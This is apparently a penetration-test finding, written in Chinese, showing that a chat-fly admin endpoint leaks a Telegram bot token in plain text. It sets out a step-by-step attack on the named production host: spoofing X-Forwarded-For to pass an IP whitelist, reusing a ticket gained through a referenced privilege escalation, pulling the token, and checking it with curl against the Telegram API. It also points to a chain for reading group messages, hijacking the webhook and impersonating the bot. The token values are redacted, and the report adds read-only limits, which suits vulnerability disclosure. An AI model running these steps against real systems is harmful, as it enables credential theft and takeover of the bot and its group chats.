# chat-fly 管理面 bot_list 明文泄露 Telegram bot token

## 结论
`/v1/admin/agent/bot_list` 对任一有效坐席会话返回本租户 Telegram 机器人的**完整明文 token**。
token 拿回去打 Telegram Bot API 可直接验活并对机器人行使全部管理权（本目标机器人隐私模式关闭，可读全部群消息）。

## 前置条件
- 一个有效的 chat-fly 坐席/管理会话 ticket（`Authorization: Bearer <ticket>`；最低权限坐席通常即可，本环境超管票来自垂直越权 kb#39631）
- 请求需带出票坐席白名单内的公网 IP：`X-Forwarded-For: <whitelist_ip>`
- 直连（`curl --noproxy '*'`）；浏览器 fetch 无法设置 X-Forwarded-For

## 步骤 1：拉取机器人列表（申请）
```http
POST /v1/admin/agent/bot_list HTTP/1.1
Host: apiv2.chat-fly.com
Authorization: Bearer <REDACTED>
X-Forwarded-For: <whitelist_ip>
Content-Type: application/json

{}
```
回显（200）：
```json
{"code":0,"msg":"","data":{"total":1,"data":[
  {"botId":"8853328295","name":"chat988pay_bot","token":"<REDACTED>"}
]}}
```
`token` 字段即 `<bot_id>:<secret>` 形式的明文凭据，无需任何解密。

## 步骤 2：验活（只读）
```bash
curl -sS --noproxy '*' "https://api.telegram.org/bot<REDACTED>/getMe"
```
```json
{"ok":true,"result":{"id":8853328295,"is_bot":true,"first_name":"chat988pay_bot",
 "username":"chat988pay_bot","can_join_groups":true,
 "can_read_all_group_messages":true,"supports_guest_queries":false}}
```

判据：
- `ok:true` → 凭据有效，泄露成立。
- `can_read_all_group_messages:true` → 隐私模式关闭，机器人所在**全部群**的成员消息对持有者可读（本目标的入款/客服群消息）。
- `can_join_groups:true` → 还可被拉入新群。

## 边界与作业纪律
- 只读验证停在 `getMe`（可选 `getWebhookInfo` 看落点）。**不要** `getUpdates`：若机器人已设 webhook，会与生产端抢 update 造成丢消息。
- `setWebhook` 能证明写权限，但会切断生产投递，须先存档 `getWebhookInfo` 原值并立即复原；无授权时不要做。
- 未读群消息、未改任何配置。凭据影响面以「可读全部群消息 + 可劫持 webhook」为上限，不要夸大到「直接操纵资金」。

## 阴性/边界对照
- 无票访问同前缀 `/v1/admin/agent/login_log` → `401` 49B「path authentication required」：管理面按会话鉴权，说明本条依赖有效坐席票，不是匿名泄露。
- 若 `getMe` 返回 401 或 `{"ok":false,"description":"Unauthorized"}` → token 已失效/被轮换，泄露不成立。
- 端点首次请求曾超时（000），重试即通 —— 出口网络抖动，不要误判为封禁。

## 与同类路径的关系
- 同族 DB 侧路径：`ans_im_bot` 表明文存 token（kb#39755，需 SQL 只读通道）。
- 本条是 **API 面**等价路径：只要一个坐席会话，一条 POST 即出 token，不必进数据库。
- token 后续接管链（读会话 / 劫持 webhook / 冒充发信）见 tg-bot-token-takeover-chain；要做"零影响写权限证明"用幂等 setMyCommands。